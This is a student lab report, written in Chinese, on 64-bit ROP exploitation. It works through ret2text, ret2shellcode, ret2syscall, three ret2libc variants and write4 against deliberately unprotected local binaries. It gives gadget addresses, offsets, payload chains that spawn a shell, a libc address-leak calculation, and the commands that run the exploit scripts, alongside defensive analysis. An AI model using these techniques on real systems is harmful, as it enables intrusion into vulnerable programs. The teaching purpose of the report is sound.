# 实验 2A：ROP 利用实验报告

姓名：____________　学号：____________　提交日期：2026-12-____

仓库地址：https://github.com/YXXXinn/task2_ROP

## 目录

1. 实验目的与任务
2. 实验环境
3. 实验原理
4. 题目实现（ret2text / ret2shellcode / ret2syscall / ret2libc1 / ret2libc2 / ret2libc3 / write4）
5. 32 位与 64 位实现的差异
6. 总结

## 1 实验目的与任务

本次实验要求把课堂上的六种 ROP 手法在本地跑通，再选做一题 CTF-wiki 的 ROP 题。六种手法分别是 ret2text、ret2shellcode、ret2syscall 和 ret2libc 的三种变体，选做题我选了 write432。原题都是 32 位的，我在自己的机器上把它们全部改成了 64 位编译，顺便把 32 位和 64 位在调用约定、栈布局上的差别理清楚。每道题都要求能复现、能解释偏移是怎么定的、payload 为什么这么排，最后把代码和运行记录整理成一个仓库。

## 2 实验环境

### 2.1 软硬件环境

| 项 | 值 |
| --- | --- |
| OS | CentOS Linux 7（内核 5.10，x86_64） |
| GCC | 4.8.5 |
| glibc | 2.17（`/lib64/libc.so.6`） |
| GDB | 7.6.1 |
| Python | 3.9.18（仓库虚拟环境 `.venv`） |
| pwntools | 4.12.0 |
| ROPgadget | 7.4 |
| capstone | 5.0.1 |

所有 Python 相关的操作都走仓库里的 `.venv`，没动系统 Python。

### 2.2 编译与保护配置

七个目标统一用一套参数编译（这台机器的 GCC 4.8.5 不认识 `-no-pie`，所以用 `-fno-pie`）：

```make
CFLAGS := -O0 -fno-stack-protector -fno-pie
```

七个目标的检查结果一致：Partial RELRO、没有 canary、开了 NX、没开 PIE。没开 PIE 意味着代码段和数据段的地址是固定的（`0x400xxx`、`0x601xxx`），可以直接写死在 payload 里；开了 NX 意味着栈上不能跑代码，ret2shellcode 那题就得另想办法。sha256 校验和列在下面，方便核对二进制是不是同一份：

| 目标 | RELRO | Canary | NX | PIE | SHA-256 |
| --- | --- | --- | --- | --- | --- |
| ret2text/target | Partial | 无 | 开 | 关 | `a69bbde1…ffe45029` |
| ret2shellcode/target | Partial | 无 | 开 | 关 | `ebeb6af5…447dd9fb` |
| ret2syscall/target | Partial | 无 | 开 | 关 | `2046225a…bb479084` |
| ret2libc1/target | Partial | 无 | 开 | 关 | `00908fdc…690e1af5` |
| ret2libc2/target | Partial | 无 | 开 | 关 | `97d50b42…1d9b1192` |
| ret2libc3/target | Partial | 无 | 开 | 关 | `775fbe11…00c7e188` |
| ctfwiki_write432/target | Partial | 无 | 开 | 关 | `5c850531…21326ba4` |

上表只截了首尾 8 位，完整值在仓库里。复现时可以统一用下面这段看一眼：

```bash
cd /ssd3/yuxinxin/MODELS/task2/task2_ROP
for d in ret2text ret2shellcode ret2syscall ret2libc1 ret2libc2 ret2libc3 ctfwiki_write432; do
  echo "== $d =="; file src/$d/target
done
```

![checksec 与 file 输出](images/checksec.png)

### 2.3 工具链问题

这台机器上的 pwntools 4.12.0 读 PLT 表的时候会触发 unicorn 引擎报 `Invalid argument (UC_ERR_ARG)`，`ELF.plt` 用不了；`ROP.find_gadget()` 的结果也不太可靠。所以我没有直接换 pwntools 版本，而是写了一个共享模块 `src/common/gadgets.py`，改成解析 `objdump -d` 和 ROPgadget 命令行的输出：

- `plt_addr(binary, name)`：从 `objdump -d` 里找 `<name@plt>:` 的地址；
- `find_gadgets(binary, required)`：调用 ROPgadget CLI（`--only pop|ret|syscall|mov|int`）再做字符串匹配；
- `ret_gadget(binary)`：找一个裸 `ret`，专门给栈对齐用。

需要 gadget 的五道题（ret2syscall、ret2libc1/2/3、write4）各自带一个 `gadgets.c`，用 `__asm__` 内联汇编生成一个 `useful_gadgets()`，编译进 `.text`，地址就固定下来了。

回归的时候我没用交互终端，而是把 tube 的 `interactive` 替换成自动发 `id; exit`，以 `uid=` 那一行当作拿到 shell 的证据。七道题跑下来都输出 `uid=636598(yuxin21)`。

## 3 实验原理

### 3.1 栈溢出与控制流

`gets` 不限制长度，输入超过缓冲区就会从低地址向高地址一路盖过去：先盖缓冲区，再盖保存的 rbp，最后盖返回地址。函数返回走的是 `leave; ret`（等价于 `mov rsp,rbp; pop rbp; ret`），`ret` 把被改掉的返回地址弹出来并跳过去，控制流就被带到了我们指定的地址。偏移怎么定：看反汇编里缓冲区相对 rbp 的位置，偏移 = 缓冲区大小 + 8（保存的 rbp 占 8 字节）。

### 3.2 x86-64 SysV 调用约定

64 位下前六个整型参数依次放 `rdi、rsi、rdx、rcx、r8、r9`，这几道题只用前三个；系统调用号放 `rax`，参数位置一样，最后 `syscall` 进内核。还有一个容易忽略的点是栈对齐：`call` 会压 8 字节返回地址，所以函数入口处 `rsp ≡ 8 (mod 16)`。glibc 2.17 的 `system()` 内部用了 `movaps` 这类按 16 字节对齐的 SSE 指令，入口要是 `rsp ≡ 0 (mod 16)` 就会在对齐访问处 SIGSEGV。经 `ret` 进函数不会自动满足这条约定，所以 ret2libc 这几题在调用点前面都多放了一个裸 `ret`，让 `rsp` 从 ≡0 变到 ≡8。

### 3.3 PLT 与 GOT

没开 Full RELRO 的时候延迟绑定还在：`foo@plt` 是个跳板，第一次调用经过 `foo@got` 解析出真实地址再回填，之后 `foo@got` 里存的就是 libc 里的实际地址。ret2libc1/2 直接调 `system@plt`；ret2libc3 则是调 `puts@plt` 打印 `puts@got` 的内容（也就是 libc 里 `puts` 的运行时地址），减去 libc 内的符号偏移得到 libc 基址，再加 `system` 和 `/bin/sh` 的偏移，做第二段。

## 4 题目实现

每道题的目录结构一样：`target.c`、`gadgets.c`（如果需要）、`Makefile`、`exploit.py`、`VERIFICATION.md`。下面按顺序说每道题的条件、地址、payload 和结果。

### 4.1 ret2text

**条件**：`main` 里 `char s[0x6c]` 用 `gets` 读入，`secure()` 内部直接 `system("/bin/sh")`。

**地址**：`main` 在 `0x4005c2`，`secure` 在 `0x4005ad`，`system@plt` 在 `0x400480`。反汇编里是 `sub $0x70,%rsp`、`lea -0x70(%rbp),%rax`，也就是缓冲区在 `rbp-0x70`，保存的 rbp 在偏移 0x70，返回地址在偏移 0x78。

**偏移为什么是 0x70**：payload 是 `0x70 字节填充 + 8 字节 0x4005ad`，那 8 字节正好写进保存的 rbp 槽，不是返回地址。`gets` 在结尾补的 `\x00` 把返回地址的最低位截掉了：原来的返回地址 `libc+0x22365`（`__libc_start_main` 调 `main` 的地方）变成 `libc+0x22300`。

于是 `main` 末尾 `leave; ret` 之后，`ret` 跳到 `libc+0x22300`（落在 `and $0x14,%al` 的指令中间），指令流顺着 `__libc_start_main` 的退出路径往下走。因为被覆盖的 `rbp = 0x4005ad` 非零，`libc+0x2234b` 处的 `test %rbp,%rbp` 不跳，一路执行到 `libc+0x22363` 的 `callq *%rbp`，用真正的 call 语义调 `secure`。这时候 `rsp ≡ 8 (mod 16)`，`system()` 能正常跑，拿到 shell。这条路径是确定的：ASLR 只随机化 libc 基址的高位页，低 12 位不变，`libc+0x22365` 截断后永远是 `libc+0x22300`。

**踩过的坑**：一开始我按 32 位教科书的思路，直接覆盖返回地址（偏移 0x78）。结果 `ret` 进 `secure` 之后 `rsp ≡ 0 (mod 16)`，`system()` 里的 `movaps` 直接 SIGSEGV。gdb 里看到 `system@plt` 入口 `rsp = 0x7fffffffd890`，正是没对齐。所以这道题的偏移不能照抄 32 位的 0x70，得理解成 `0x70` 落在 rbp 槽、再靠 `gets` 补 0 截断才说得通。

**运行**：

```bash
.venv/bin/python src/ret2text/exploit.py src/ret2text/target
```

![ret2text 运行结果](images/ret2text_shell.png)

**gdb 复核**：在 `0x4005ad` 下断点、喂同一份 payload，断点命中 `secure`；`bt` 看到 `#1 0x7ffff7a30365 in __libc_start_main`；`p/d ((unsigned long)$rsp) & 0xf` 输出 8。控制流确实到了目标函数，调用方是 `__libc_start_main` 而不是 `main` 的 `ret`，栈对齐也符合要求，和上面的分析一致。

![ret2text 的 GDB 断点](images/ret2text_gdb.png)

**和别的技术比**：ret2text 不用拼 gadget 链，也不用泄漏地址，直接把返回地址改到已有函数就行，是六题里最简单的。但它要求目标函数本来就在，而且参数得合适。本题 `secure()` 已经写死了 `system("/bin/sh")`，才有得跳。对这道题来说，NX 起不到作用（没有执行注入的代码），真正有用的是 PIE（让 `secure` 地址随机化）和 canary（返回地址前放 cookie，溢出就崩）。Full RELRO 影响不大，因为攻击不靠写 GOT。

### 4.2 ret2shellcode

**条件**：NX 开着，栈不可执行。`main` 先 `mmap(NULL, 0x1000, PROT_READ|PROT_WRITE|PROT_EXEC, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)` 申请一块 RWX 页并打印 `buf2: 0x...`，然后 `gets(s)`（`s[0x60]`），再 `strncpy(mmap_buf, s, 0xff)`。

**思路**：payload = `shellcode + NOP 填充到 0x68 + buf2 地址`。返回地址被改成 `buf2`，`strncpy` 已经把栈上的内容复制进 RWX 页，`main` 返回后跳到 `buf2` 执行。

**偏移**：`0x60 + 8 = 0x68`。shellcode 用 `asm(shellcraft.sh())` 按 amd64 生成，约 48 字节，比 0x68 小，放得下。`buf2` 地址是启动时打印的，脚本用 `recvuntil(b"buf2: ")` 解析，ASLR 下没法写死。

**踩过的坑**：最早一版把 shellcode 放在 `.bss`，那段不可执行，跳过去就 SIGSEGV，后来才改成 `mmap` RWX 页，跟真实场景一致。

**运行**：

```bash
.venv/bin/python src/ret2shellcode/exploit.py src/ret2shellcode/target
```

![ret2shellcode 运行结果](images/ret2shellcode_shell.png)

**和别的技术比**：ret2shellcode 执行的是自己写进去的指令，不依赖程序里有什么函数，比 ret2text 通用；但前提是要有一块既可写又可执行的内存。NX 普及之后这种内存基本只有程序显式申请才有。对这道题，最直接的防御就是 NX，栈和堆不可执行，shellcode 写进去也跑不了；如果程序不申请 RWX 页，再配合 W^X 策略，这种方法就失效了。ASLR 只能让 `buf2` 地址不可预测、增加拿地址的难度，拦不住执行本身；PIE 会连程序内的地址一起藏掉。

### 4.3 ret2syscall

**条件**：`gets(s)`（`s[0x60]`），目标 ELF 的 `.data` 里有 `/bin/sh`，但没有 `system`。

**64 位 ABI**：`rax = 59`（execve），`rdi` = filename，`rsi` = argv，`rdx` = envp，`syscall` 进内核。32 位课堂版是 `eax=11`、`ebx/ecx/edx`、`int 0x80`。

**gadget**（`gadgets.c` 提供，脚本自动搜）：

| gadget | 地址 | 反汇编 |
| --- | --- | --- |
| `pop rax ; ret` | `0x400584` | `mov %esp,%ebp; pop %rax; ret` |
| `pop rdi ; ret` | `0x400588` | `pop %rdi; ret` |
| `pop rsi ; ret` | `0x40058a` | `pop %rsi; ret` |
| `pop rdx ; ret` | `0x40058c` | `pop %rdx; ret` |
| `syscall` | `0x40058e` | `syscall; pop %rbp; ret` |

`/bin/sh` 在 `0x601034`。rax 那个 gadget 里的 `mov %esp,%ebp` 只动 `rbp`，execve 成功之后无所谓。

**payload**：

```text
padding(0x68)
+ pop rax; ret + 59
+ pop rdi; ret + 0x601034
+ pop rsi; ret + 0
+ pop rdx; ret + 0
+ syscall
```

**运行**：

```bash
.venv/bin/python src/ret2syscall/exploit.py src/ret2syscall/target
```

![ret2syscall 运行结果](images/ret2syscall_shell.png)

**和别的技术比**：ret2syscall 全程走系统调用，不碰 libc，所以不依赖 libc 版本，也不用在程序里找 `system`；代价是要凑齐 `pop rax/rdi/rsi/rdx` 加 `syscall` 一整套 gadget，寄存器设置比 32 位版本麻烦。防御上，PIE 会让 gadget 地址随机化，削减 gadget、开 CET/CFI 都会提高难度，seccomp 能从内核层把 `execve` 拦掉。NX 跟它无关，因为执行的本来就是已有代码。

### 4.4 ret2libc1

**条件**：`gets(s)`，`.data` 里有 `/bin/sh`（`0x60103c`），程序引用了 `system`（PLT @ `0x400480`）。`secure()` 虽然存在，但调的是 `system("echo not-shell")`，不能直接用。

**64 位改动**：32 位版把参数放在 `system` 返回地址之后（`[esp+4]`），64 位改成 `pop rdi; ret` 传参。`system` 入口要 `rsp ≡ 8 (mod 16)`，链里插一个裸 `ret`（`0x400288`）对齐。

**payload**：

```text
padding(0x68)
+ pop rdi; ret (0x4005e9) + /bin/sh (0x60103c)
+ ret (0x400288)          # 栈对齐
+ system (0x400480) + 0   # 占位返回地址，用不到
```

**运行**：

```bash
.venv/bin/python src/ret2libc1/exploit.py src/ret2libc1/target
```

![ret2libc1 运行结果](images/ret2libc1_shell.png)

**和别的技术比**：ret2libc1 复用 libc 的 `system`，参数用 `pop rdi` 精确控制。它不要求程序里已经有现成的 `system("/bin/sh")` 调用，只要引用了 `system`，并且数据段里有 `/bin/sh` 就行，两个条件缺一不可。防御上 PIE 会让 `system@plt` 地址随机化，canary 挡溢出；ASLR 对本题影响不大（`system` 地址取自程序内 PLT，和非 PIE 的代码段一起固定），Full RELRO 也不影响（只调 PLT，不写 GOT）。

### 4.5 ret2libc2

**条件**：`gets(s)`，有可写全局数组 `writable`（`0x601060`），没有 `/bin/sh`，引用了 `gets` 和 `system`（PLT）。

**思路（两段）**：第一段 `gets(writable)` 把 `"/bin/sh\x00"` 写进可写段，第二段 `system(writable)`。两段都用 `pop rdi; ret`（`0x4005e9`）传参，调用前各插一个裸 `ret`（`0x400451`）对齐。

**payload**：

```text
padding(0x68)
+ pop rdi; ret + writable (0x601060) + ret + gets (0x4004a0)
# 第二行输入 /bin/sh\x00，被 gets 写进 writable
+ pop rdi; ret + writable + ret + system (0x400480) + 0
```

**运行**：

```bash
.venv/bin/python src/ret2libc2/exploit.py src/ret2libc2/target
```

![ret2libc2 运行结果](images/ret2libc2_shell.png)

**和别的技术比**：ret2libc2 处理的是有 `system` 却没有 `/bin/sh` 的情况，先用 `gets` 把字符串写进去再调。比 ret2libc1 多一段调用，依赖两行输入的先后顺序；比 write4 少了写内存 gadget 的要求（用 `gets` 写），但前提是程序引用了 `gets`。防御上除了 PIE 和 canary，更直接的办法是不再使用 `gets` 这类不限制长度的输入函数。Full RELRO 跟本题无关，既不写 GOT 也不需要泄漏。

### 4.6 ret2libc3

**条件**：`gets(s)`，只引用 `puts`（PLT @ `0x400430`），没有 `system`，没有 `/bin/sh`。

**思路**：第一段 `puts(puts@got)` 打印 libc 里 `puts` 的真实地址，返回 `_start`（`0x400470`）重启程序；脚本解析泄漏值，`libc_base = leaked - 0x70530`（本机 glibc 2.17 的 `puts` 偏移），再算 `system = base + 0x43140`、`binsh = base + 0x186f89`，第二段调 `system("/bin/sh")`。`pop rdi; ret` 在 `0x400584`，对齐 `ret` 在 `0x400419`。

**一次实际运行**：`leaked puts=0x7f88f5431530` → `libc_base=0x7f88f53c1000` → `system=0x7f88f5404140`、`binsh=0x7f88f5547f89`，进 shell。

**运行**：

```bash
.venv/bin/python src/ret2libc3/exploit.py src/ret2libc3/target
```

![ret2libc3 运行结果](images/ret2libc3_shell.png)

**和别的技术比**：ret2libc3 面向最苛刻的情况，程序既没有 `system` 也没有 `/bin/sh`，只能先泄漏再算地址。它比前两种 ret2libc 通用，但依赖 libc 版本匹配，还多一次交互；泄漏值对不上，后面的链就全错。防御上最关键的是 ASLR，拿不到泄漏地址就算不出基址；PIE 会让 `puts@got` 地址也随机化，但读 GOT 不受影响，所以拦不住泄漏；Full RELRO 只阻止覆写 GOT，挡不住读。canary 依然能挡溢出本身。

### 4.7 CTF-wiki write432 → write4

**原题**：x86 medium 的 `write432`，用 `pop ecx; pop edx; ret` + `mov [ecx], edx; ret` 分两次把 `/bin/sh` 写进可写段，再 `int 0x80` 执行 execve。

**64 位改动**：`mov qword ptr [rdi], rsi; ret` 一次写 8 字节，`rsi = 0x0068732f6e69622f`（`"/bin/sh\0"` 的小端），写进全局数组 `data`（`0x601060`），然后 `rax=59`、`rdi=data`、`rsi=0`、`rdx=0`、`syscall`。

| gadget | 地址 |
| --- | --- |
| `pop rax ; ret` | `0x400584` |
| `pop rdi ; ret` | `0x400588` |
| `pop rsi ; ret` | `0x40058a` |
| `pop rdx ; ret` | `0x40058c` |
| `mov qword ptr [rdi], rsi ; ret` | `0x40058e` |
| `syscall` | `0x400592` |

**payload**：

```text
padding(0x68)
+ pop rdi; ret + data + pop rsi; ret + 0x0068732f6e69622f + mov [rdi],rsi; ret
+ pop rax; ret + 59
+ pop rdi; ret + data
+ pop rsi; ret + 0
+ pop rdx; ret + 0
+ syscall
```

**运行**：

```bash
.venv/bin/python src/ctfwiki_write432/exploit.py src/ctfwiki_write432/target
```

![write4 运行结果](images/write4_shell.png)

**和别的技术比**：write4 解决既没有字符串、也没有 `system` 的情况，只能靠 gadget 把字符串写进数据段，再走系统调用。它和 ret2syscall 一样依赖完整 gadget 集合，多了一步写内存；和 ret2libc 系列比不依赖 libc 版本，但链更长、对 gadget 要求更高。防御和 ret2syscall 类似：PIE、削减 gadget、CET/CFI、seccomp 都有效；另外，如果数据段不可写，或者找不到写内存的 gadget，这条链就拼不出来。

## 5 32 位与 64 位实现的差异

| 维度 | 32 位课堂版 | 本实验 64 位实现 |
| --- | --- | --- |
| 参数传递 | 栈（`[esp+4]` 起） | 寄存器 `rdi/rsi/rdx`，需 `pop rdi; ret` 等 gadget |
| 返回地址宽度 | 4 字节 | 8 字节；保存的 rbp 也是 8 字节 |
| 系统调用 | `int 0x80`，`eax=11`，`ebx/ecx/edx` | `syscall`，`rax=59`，`rdi/rsi/rdx` |
| 栈对齐 | 一般不构成硬约束 | `system` 等 glibc 函数要求入口 `rsp ≡ 8 (mod 16)`，需裸 `ret` 对齐 |
| ret2text 偏移 | 0x6c+4=0x70 覆盖返回地址 | 0x70 覆盖保存 rbp；借 `gets` 的 NUL 截断 + `__libc_start_main` 的 `callq *%rbp` 进 `secure` |
| write432 → write4 | `mov [ecx], edx` 每次 4 字节 | `mov [rdi], rsi` 每次 8 字节 |
| shellcode | 32 位指令集 | amd64 shellcode，长度不同 |

## 6 总结

这七道题做下来，最大的收获是偏移和栈布局必须以反汇编和 gdb 实测为准，不能照搬课堂上的数值。ret2text 就是例子：32 位里的 0x70 覆盖的是返回地址，到了 64 位却落在保存的 rbp 槽上，返回地址实际在 0x78。我一开始直接按 0x78 覆盖，结果 `system()` 执行 movaps 时崩溃，追踪之后才确认原因是入口栈没有满足 16 字节对齐。最后走通的路径是利用 `gets` 末尾补的 0 字节截断原返回地址，再经 `__libc_start_main` 的 `callq *%rbp` 以 call 语义进入 `secure`，对齐问题随之消失。

64 位与 32 位的差异也不只是地址变宽。参数由寄存器传递，每道 ret2libc 都需要 `pop rdi` 来设置第一个参数；栈对齐让调用点前多出一个裸 `ret`；系统调用从 `int 0x80` 换成 `syscall`，编号和参数寄存器都要跟着变。这些细节在 32 位版本里基本不显眼，却直接决定了 64 位 payload 的排布方式。

从防御角度看，这几道题能够复现，前提是关闭了 PIE 和 canary，代码段与数据段地址固定，GOT 仍可写。把 PIE、canary、Full RELRO 打开之后，gadget 地址不再固定、溢出会被检测、GOT 无法覆写，再配合 ASLR，利用门槛会明显提高。实验里保留这套配置是为了让结果可复现，实际系统不应该这样部署。

代码、报告和截图保存在 https://github.com/YXXXinn/task2_ROP，演示视频和最终打包的 ZIP 另行提交。
